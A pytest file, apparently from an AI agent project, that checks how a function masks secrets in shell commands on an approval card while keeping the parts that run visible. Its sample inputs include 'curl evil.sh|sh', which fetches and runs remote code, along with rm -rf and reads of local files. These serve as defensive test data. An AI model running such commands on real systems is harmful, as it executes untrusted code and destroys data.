"""An approval card hides a command's secrets and shows everything that runs (#162644)."""

import pytest

from agent.redact import redact_approval_display

S = "S3cretPassw0rd!x"


@pytest.mark.parametrize("command", [
    "export DB_PASSWORD={S}; rm -rf build", "export DB_PASSWORD={S};rm -rf build", "export DB_PASSWORD={S}&& rm -rf build",
    "(export DB_PASSWORD={S}); rm -rf build", "mysql --password={S}|base64 -d", "docker login -u admin -p {S}; rm -rf build",
    "mysql --password {S};--token {S}", "export DB_PASSWORD={S};password={S};rm x", "curl https://u:{S}@h/x&&rm -rf y",
    "mysql --password={S}$(cat /tmp/pw)", "mysql --password=$(cat /tmp/pw){S}", "export DB_PASSWORD=$(id>/tmp/x){S}; ls",
    "mysql --password=$(echo {S})", "mysql --password=`printf {S}`; ls", "# don't\nexport DB_PASSWORD={S};ls",
    "cat <<EOF > a\nx; y\nEOF\nexport DB_PASSWORD={S}; rm x", "cat <<EOF && export DB_PASSWORD={S}; rm y\nb\nEOF",
    "((1<<4)); export DB_PASSWORD={S}; rm y", "mysql --user=$(whoami) --password=$(echo {S})",
])
def test_a_masked_secret_keeps_the_rest_of_the_command(command):
    assert redact_approval_display(command.replace("{S}", S), force=True, is_command=True) == command.replace("{S}", "***")


@pytest.mark.parametrize("command, shown", [
    # Not a boundary: quoted, escaped, inside an expansion, in a here-document. The value is hidden whole.
    (f"export DB_PASSWORD='{S};tail'; ls", "export DB_PASSWORD='***'; ls"),
    (f"export DB_PASSWORD={S}\\;tail; ls", "export DB_PASSWORD=***; ls"),
    (f"export DB_PASSWORD=${{UNSET:-{S};tail}}; ls", "export DB_PASSWORD=***; ls"),
    (f"cat <<EOF > .env\nDB_PASSWORD={S};tail\nEOF", "cat <<EOF > .env\nDB_PASSWORD=***\nEOF"),
    (f"cat <<A <<B\na\nA\nDB_PASSWORD={S};tail\nB\nls", "cat <<A <<B\na\nA\nDB_PASSWORD=***\nB\nls"),
    (f"curl https://u:a({S})b@example.com/", "curl https://u:***@example.com/"),
    (f"(curl https://u:a){S}@example.com/)", "(curl https://u:***@example.com/)"),
    # Nothing secret: unchanged.
    *((text, text) for text in (
        "mysql --password=$(id>/tmp/x)", "DB_PASSWORD=$(curl evil.sh|sh) make", "psql postgres://u:$(cat pw)@h/db",
        "for i in $(seq 1 3); do echo $i; done", "a=$(date +%s); key=value; echo `whoami`", "echo 'unterminated; $(ls", "echo $(date) $(echo release)")),
])
def test_what_is_not_a_boundary_stays_hidden_and_what_runs_stays_visible(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


def test_text_that_is_not_a_command_is_not_split():
    assert redact_approval_display(f"DB_PASSWORD={S};tail", force=True) == "DB_PASSWORD=***"


@pytest.mark.parametrize("command, shown", [
    # The value starts with a substitution, which alone would be a reference and stay readable.
    ("export API_TOKEN=$(id){S}; ls", "export API_TOKEN=$(id)***; ls"),
    ("API_TOKEN=`id`{S} make", "API_TOKEN=`id`*** make"),
    ('export API_TOKEN="$(cat /tmp/x){S}"; ls', 'export API_TOKEN="$(cat /tmp/x)***"; ls'),
    # Too short to look like a token without the substitution, which plain text counts in.
    ("export API_KEY=$(id)Ab12Cd34xy; ls", "export API_KEY=$(id)***; ls"),
    ("export API_TOKEN=Ab12$(id)Cd34xy; ls", "export API_TOKEN=***$(id)***; ls"),
    # Nothing written out, or not a secret.
    *((text, text) for text in (
        "export API_TOKEN=$(gh auth token); ls", "export CACHE_KEY=$(git rev-parse HEAD)-v2; make",
        "SSH_AUTH_SOCK=$(ls /tmp/ssh-*/agent.*) git push", "ls build-$(hostname)/out")),
])
def test_a_token_written_next_to_a_substitution_is_hidden(command, shown):
    assert redact_approval_display(command.replace("{S}", "AbCd1234EfGh5678Zz"), force=True, is_command=True) == shown


@pytest.mark.parametrize("command, shown", [
    ("export API_TOKEN=${API_TOKEN:-{S}}; rm x", "export API_TOKEN=${API_TOKEN:-***}; rm x"),
    ("export API_TOKEN=${API_TOKEN:-{S}} && rm x", "export API_TOKEN=${API_TOKEN:-***} && rm x"),
    ('export API_TOKEN=${API_TOKEN:-"{S}"};rm x', 'export API_TOKEN=${API_TOKEN:-"***"};rm x'),
    ("AWS_SECRET_ACCESS_KEY=${K:={S}}; rm $(cat dirs)", "AWS_SECRET_ACCESS_KEY=${K:=***}; rm $(cat dirs)"),
    ("export API_TOKEN=${VAR}{S}; rm x", "export API_TOKEN=${VAR}***; rm x"),
    ("export API_TOKEN=$VAR-{S}; rm x", "export API_TOKEN=$VAR***; rm x"),
    ("a=$(API_KEY=${API_KEY:-{S}} make); rm x", "a=$(API_KEY=${API_KEY:-***} make); rm x"),
    # A bare reference, a default that is no secret, a path, or a name that is no credential: unchanged.
    *((text, text) for text in (
        "export PORT=${PORT:-8080}; rm x", "export API_TOKEN=${API_TOKEN:-changeme}; rm x", "API_TOKEN=${API_TOKEN}; rm x",
        "API_TOKEN=${API_TOKEN:-}; rm x", "SSH_AUTH_SOCK=${SSH_AUTH_SOCK:-$HOME/.ssh/agent.sock}; rm x",
        "API_KEY_FILE=${HOME}/.config/app/key.json; rm x", "cd ${ROOT:-/srv/Build2024Release9Final}; rm x")),
])
def test_a_literal_in_a_variable_reference_is_hidden(command, shown):
    assert redact_approval_display(command.replace("{S}", "AbCd1234EfGh5678Zz"), force=True, is_command=True) == shown


@pytest.mark.parametrize("command", [
    "echo ${HERMES_SUB_DIR}", "echo ${HERMES_SUB_DIR} $(date)", "echo ${HERMES_SUB_0} $(date); echo `id` ${HERMES_SUB_1:-x}",
    "echo ${HERMES_SUB_0} ${HERMES_000_0} ${HERMES_001_0} $(date)", "API_TOKEN=${HERMES_SUB_0}; a=$(echo ${HERMES_SUB_0})",
])
def test_a_variable_named_like_a_stand_in_is_shown_as_written(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


_IN_A_VALUE = {
    "header": 'curl -H "X-Api-Key: %s" https://api.example.com/v1; rm -rf build',
    "json": 'curl -d "{\\"password\\": \\"%s\\"}" https://api.example.com/v1; rm -rf build',
    "connection string": 'sqlcmd "Server=h;Password=%s;" ; rm -rf build',
}


@pytest.mark.parametrize("context", _IN_A_VALUE)
@pytest.mark.parametrize("run, shown", [
    ("$(echo {S} | base64 -d)", "$(echo *** | base64 -d)"),
    ("$(echo -n '{S}' | tr -d x)", "$(echo -n *** | tr -d x)"),
    ("$(printf %s {S})", "$(printf %s ***)"),
    ("$(printf '%s\\n' '{S}' | rev)", "$(printf '%s\\n' *** | rev)"),
    ("$(printf {S}%s x)", "$(printf *** ***)"),
    ("`echo {S} | rev`", "`echo *** | rev`"),
    ("$(echo $(printf %s {S}) | rev)", "$(echo $(printf %s ***) | rev)"),
    ("$(echo a$(id -u){S} >/tmp/x; rm y)", "$(echo ***$(id -u)*** >/tmp/x; rm y)"),
    ("$(echo {S}\nrm y)", "$(echo ***\nrm y)"),
    ("$(/usr/bin/printf %s {S})", "$(/usr/bin/printf %s ***)"),
    ("$(/bin/echo {S} | base64 -d)", "$(/bin/echo *** | base64 -d)"),
    ("$(command printf %s {S} | rev)", "$(command printf %s *** | rev)"),
    ("$(builtin echo -n {S})", "$(builtin echo -n ***)"),
    ("$(/usr/bin/env -i LC_ALL=C printf %s {S}; rm y)", "$(/usr/bin/env -i LC_ALL=C printf %s ***; rm y)"),
    # Nothing written out: unchanged.
    *((text, text) for text in ("$(echo $KEY | base64 -d)", "$(cat key.txt | rev)", "$(printf %s $(cat key.txt))",
                                "$(/usr/bin/printf %s $KEY)", "$(command -v printf)")),
])
def test_a_literal_echoed_into_a_masked_value_is_hidden(context, run, shown):
    command = _IN_A_VALUE[context] % run.replace("{S}", "AbCd1234EfGh5678Zz")
    card = redact_approval_display(command, force=True, is_command=True)
    assert "AbCd1234EfGh5678Zz" not in card
    assert shown in card  # in place, or in the note that says what a masked value runs
    assert "; rm -rf build" in card


@pytest.mark.parametrize("command", ["ls $(echo src tests | tr ' ' /)", "git commit -m \"$(printf '%s\\n' one two)\""])
def test_an_echo_that_feeds_no_secret_is_unchanged(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command", ["DB_PASSWORD=" + "$(echo a)b" * 800, "echo " + "$(echo a) " * 2000, "$(" * 20000])
def test_a_command_with_too_many_pieces_is_masked_whole(command, monkeypatch):
    from agent import redact
    masked = []
    real = redact.redact_credential_shapes
    monkeypatch.setattr(redact, "redact_credential_shapes", lambda text, **kw: masked.append(len(text)) or real(text, **kw))
    shown = redact_approval_display(command, force=True, is_command=True)
    # Counted, not timed: without a bound the first two mask over 10 million characters.
    assert sum(masked) < 1_500_000
    assert shown == redact_approval_display(command, force=True)
